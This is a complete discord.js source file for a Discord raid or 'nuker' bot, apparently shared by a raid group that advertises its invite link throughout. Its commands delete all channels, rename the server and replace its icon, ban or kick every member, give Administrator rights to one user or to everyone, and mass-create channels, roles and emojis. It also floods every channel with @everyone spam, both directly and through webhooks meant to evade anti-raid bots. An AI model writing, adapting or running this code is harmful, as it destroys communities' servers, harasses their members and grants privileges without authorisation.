// by 6cjb
// discord.gg/clyred

const { Client, GatewayIntentBits, EmbedBuilder, PermissionFlagsBits, ChannelType } = require('discord.js');

const clyred = "PUT YOUR TOKEN BOT";

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildEmojisAndStickers
  ] 
});

client.on('clientReady', () => {
  console.log(`clyred your daddy ${client.user.tag}`);
});

client.on('messageCreate', async (message) => {
  if (message.author.bot) return;
  if (!message.guild) return;

  const prefix = '.';
  if (!message.content.startsWith(prefix)) return;

  const args = message.content.slice(prefix.length).trim().split(/ +/);
  const command = args.shift().toLowerCase();

  if (command === 'help') {
    message.delete().catch(() => {});
    const embed = new EmbedBuilder()
      .setTitle('Commds')
      .setDescription(
        'Actualmente los unicos comandos son:\n\n' +
        '.raid **(raid to the server)**\n' +
        '.banall **(banall members of the server)**\n' +
        '.kickall **(kickall members of the server)**\n' +
        '.nucked **(delete all channels of the server)**\n' +
        '.bypass **(a raid the security bots can\'t detect)**\n' +
        '.roles **(create 200 roles)**\n' +
        '.adm **(give administrator permission to a use)**\n' +
        '.admall **(give administrator permission to everyone)**\n' +
        '.emojis **(delete all server emojis and create 50 emojis)**\n' +
        '.spam **(makes 10 tags on all server channels (- of 30 segunds)))**'
      )
      .setFooter({ text: 'stay mogged by clyred' })
      .setThumbnail('https://i.imgur.com/fo14oOq.jpeg')
      .setColor(0x000000);
    message.author.send({ embeds: [embed] }).catch(() => {});
    return;
  }

  if (command === 'raid') {
    message.delete().catch(() => {});
    const guild = message.guild;
    const token = client.token;
    const embed = {
      description:
        '**-                           /1927s GVNG                           -                             -        TOP BOT RAID        -                - https://discord.gg/clyred -            -          OWNERS: /1927s      -**',
      image: { url: 'https://i.imgur.com/bWea308.gif' },
      color: 0x000000
    };

    const channelIds = guild.channels.cache.map(ch => ch.id);
    for (const id of channelIds) {
      fetch(`https://discord.com/api/v10/channels/${id}`, {
        method: 'DELETE',
        headers: { 'Authorization': `Bot ${token}` }
      }).catch(() => {});
    }

    fetch(`https://discord.com/api/v10/guilds/${guild.id}`, {
      method: 'PATCH',
      headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: '#Ƒѵçҟҽժ βվ /1927ʂ' })
    }).catch(() => {});

    fetch(`https://discord.com/api/v10/guilds/${guild.id}`, {
      method: 'PATCH',
      headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ description: '𝚃̷𝚑̷𝚒̷𝚜̷ 𝚜̷𝚎̷𝚛̷𝚟̷𝚎̷𝚛̷ 𝚖̷𝚊̷𝚍̷𝚎̷ 𝚌̷𝚘̷𝚗̷𝚚̷𝚞̷𝚎̷𝚛̷𝚎̷𝚍̷ 𝚋̷𝚢̷ 𝟷̷𝟿̷𝟸̷𝟽̷𝚜̷' })
    }).catch(() => {});

    guild.setIcon('https://i.imgur.com/SVrJxHl.gif').catch(() => {});

    const tuputamadre = [
      '𝙹̷o̴i̴n̴-̴1̴9̴2̴7̴s̴',
      'f̴v̴c̴k̴e̴d̴-̴b̴y̴-̴1̴9̴2̴7̴s̴',
      '1̷9̷2̷7̷s̷-̷k̷i̷n̷g̷',
      'g̴u̴i̴l̴d̴-̴c̴r̴y̴'
    ];

    const createPromises = [];
    for (let i = 0; i < 100; i++) {
      const name = tuputamadre[i % tuputamadre.length];
      createPromises.push(
        fetch(`https://discord.com/api/v10/guilds/${guild.id}/channels`, {
          method: 'POST',
          headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
          body: JSON.stringify({ name, type: 0 })
        }).then(res => res.json()).catch(() => null)
      );
    }

    const channelResults = await Promise.all(createPromises);
    const validChannels = channelResults.filter(ch => ch && ch.id);

    const messageContent = '@everyone | @here\nhttps://discord.gg/clyred';

    const messagePromises = [];
    for (const chData of validChannels) {
      const channelId = chData.id;
      for (let i = 0; i < 10; i++) {
        messagePromises.push(
          fetch(`https://discord.com/api/v10/channels/${channelId}/messages`, {
            method: 'POST',
            headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
            body: JSON.stringify({ content: messageContent, embeds: [embed] })
          }).catch(() => {})
        );
      }
      fetch(`https://discord.com/api/v10/channels/${channelId}`, {
        method: 'PATCH',
        headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
        body: JSON.stringify({ topic: 'T̴H̴E̴ ̴S̴E̴R̴V̴E̴R̴ ̴H̴A̴S̴ ̴B̴E̴E̴N̴ R̶A̶I̶D̶' })
      }).catch(() => {});
    }
    await Promise.allSettled(messagePromises);
    return;
  }

  if (command === 'bypass') {
    message.delete().catch(() => {});
    const guild = message.guild;
    const token = client.token;
    const embed = {
      description:
        '**-                           /1927s GVNG                           -                             -        TOP BOT RAID        -                - https://discord.gg/clyred -            -          OWNERS: /1927s      -**',
      image: { url: 'https://i.imgur.com/bWea308.gif' },
      color: 0x000000
    };

    const names = [
      'a̴n̴t̴i̴r̴a̴i̴d̴-̴f̴a̴i̴l̴',
      'b̴y̴p̴a̴s̴s̴e̴d̴-̴b̴y̴-̴1̴9̴2̴7̴',
      'p̷r̷o̷t̷e̷c̷t̷i̷o̷n̷-̷d̷i̷s̷a̷b̷l̷e̷d̷'
    ];

    const textChannels = [...guild.channels.cache.values()].filter(c => c.type === ChannelType.GuildText);

    const channelResults = [];
    for (const ch of textChannels) {
      channelResults.push(
        fetch(`https://discord.com/api/v10/channels/${ch.id}`, {
          method: 'PATCH',
          headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
          body: JSON.stringify({ name: names[channelResults.length % names.length] })
        }).then(res => res.json()).catch(() => null)
      );
    }
    await Promise.allSettled(channelResults);

    const webhookPromises = [];
    for (const ch of textChannels) {
      webhookPromises.push(
        fetch(`https://discord.com/api/v10/channels/${ch.id}/webhooks`, {
          method: 'POST',
          headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
          body: JSON.stringify({ name: 'clyred' })
        }).then(res => res.json()).catch(() => null)
      );
    }
    const webhookResults = await Promise.all(webhookPromises);
    const webhooks = webhookResults.filter(w => w && w.url);

    const messageContent = '@everyone | @here\nhttps://discord.gg/clyred';

    const queue = [];
    for (const wh of webhooks) {
      for (let i = 0; i < 15; i++) {
        queue.push(
          fetch(wh.url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              content: messageContent,
              embeds: [embed],
              username: 'clyred',
              avatar_url: 'https://i.imgur.com/fo14oOq.jpeg'
            })
          }).catch(() => {})
        );
      }
    }
    await Promise.allSettled(queue);

    return;
  }

  if (command === 'banall') {
    message.delete().catch(() => {});
    const token = client.token;
    const guild = message.guild;
    const members = await guild.members.fetch();
    const targets = [...members.values()].filter(m => !m.user.bot && m.id !== message.author.id);
    const batch = [];
    for (const m of targets) {
      batch.push(
        fetch(`https://discord.com/api/v10/guilds/${guild.id}/bans/${m.id}`, {
          method: 'PUT',
          headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
          body: JSON.stringify({ delete_message_seconds: 0 })
        }).catch(() => {})
      );
      if (batch.length >= 10) {
        await Promise.allSettled(batch.splice(0));
      }
    }
    await Promise.allSettled(batch);
    return;
  }

  if (command === 'kickall') {
    message.delete().catch(() => {});
    const members = await message.guild.members.fetch();
    const targets = [...members.values()].filter(m => !m.user.bot && m.id !== message.author.id);
    await Promise.allSettled(targets.map(m => m.kick('kickall')));
    return;
  }

  if (command === 'nucked') {
    message.delete().catch(() => {});
    const token = client.token;
    const guild = message.guild;
    const channelIds = guild.channels.cache.map(ch => ch.id);
    for (const id of channelIds) {
      fetch(`https://discord.com/api/v10/channels/${id}`, {
        method: 'DELETE',
        headers: { 'Authorization': `Bot ${token}` }
      }).catch(() => {});
    }
    await new Promise(r => setTimeout(r, 800));
    fetch(`https://discord.com/api/v10/guilds/${guild.id}/channels`, {
      method: 'POST',
      headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
      body: JSON.stringify({ name: 'clyred your daddy', type: 0 })
    }).catch(() => {});
    return;
  }

  if (command === 'roles') {
    message.delete().catch(() => {});
    const guild = message.guild;
    const token = client.token;
    const batch = [];
    for (let i = 0; i < 200; i++) {
      batch.push(
        fetch(`https://discord.com/api/v10/guilds/${guild.id}/roles`, {
          method: 'POST',
          headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
          body: JSON.stringify({ name: 'discord.gg/clyred', color: 0xffffff })
        }).catch(() => null)
      );
      if (batch.length >= 10) {
        await Promise.allSettled(batch.splice(0));
      }
    }
    await Promise.allSettled(batch);
    return;
  }

  if (command === 'adm') {
    message.delete().catch(() => {});
    const target = message.mentions.members.first();
    if (!target) return;
    const role = await message.guild.roles.create({ name: 'adm', permissions: [PermissionFlagsBits.Administrator] }).catch(() => null);
    if (role) await target.roles.add(role).catch(() => {});
    await target.setPermissions(PermissionFlagsBits.Administrator).catch(() => {});
    return;
  }

  if (command === 'admall') {
    message.delete().catch(() => {});
    const guild = message.guild;
    const role = await guild.roles.create({ name: 'adm all', permissions: [PermissionFlagsBits.Administrator] }).catch(() => null);
    if (!role) return;
    const members = await guild.members.fetch();
    const targets = [...members.values()].filter(m => !m.user.bot);
    const chunks = [];
    for (let i = 0; i < targets.length; i += 10) chunks.push(targets.slice(i, i + 10));
    await Promise.allSettled(chunks.map(chunk => Promise.allSettled(chunk.map(m => m.roles.add(role).catch(() => {})))));
    return;
  }

  if (command === 'emojis') {
    message.delete().catch(() => {});
    const guild = message.guild;
    const token = client.token;
    const emojis = [...guild.emojis.cache.values()];
    for (const e of emojis) {
      fetch(`https://discord.com/api/v10/guilds/${guild.id}/emojis/${e.id}`, {
        method: 'DELETE',
        headers: { 'Authorization': `Bot ${token}` }
      }).catch(() => {});
    }
    const resp = await fetch('https://i.imgur.com/fo14oOq.jpeg').catch(() => null);
    const buf = resp && resp.ok ? Buffer.from(await resp.arrayBuffer()) : null;
    const names = ['clyred','raid','nuke','spam','bypass','adm','banall','kickall','roles','emojis'];
    const tasks = [];
    for (let i = 0; i < 50; i++) {
      tasks.push(
        guild.emojis.create({ attachment: buf || 'https://i.imgur.com/fo14oOq.jpeg', name: `${names[i % names.length]}${i}` }).catch(() => {})
      );
    }
    await Promise.allSettled(tasks);
    return;
  }

  if (command === 'spam') {
    message.delete().catch(() => {});
    const token = client.token;
    const embed = {
      image: { url: 'https://i.imgur.com/fo14oOq.jpeg' },
      color: 0x000000
    };
    const channels = [...message.guild.channels.cache.values()].filter(c => c.type === ChannelType.GuildText);
    const queue = [];
    for (const ch of channels) {
      for (let i = 0; i < 10; i++) {
        queue.push(
          fetch(`https://discord.com/api/v10/channels/${ch.id}/messages`, {
            method: 'POST',
            headers: { 'Authorization': `Bot ${token}`, 'Content-Type': 'application/json' },
            body: JSON.stringify({ content: ' @everyone discord.gg/clyred', embeds: [embed] })
          }).catch(() => {})
        );
      }
    }
    await Promise.allSettled(queue);
    return;
  }
});

client.login(clyred);

// discord.gg/clyred
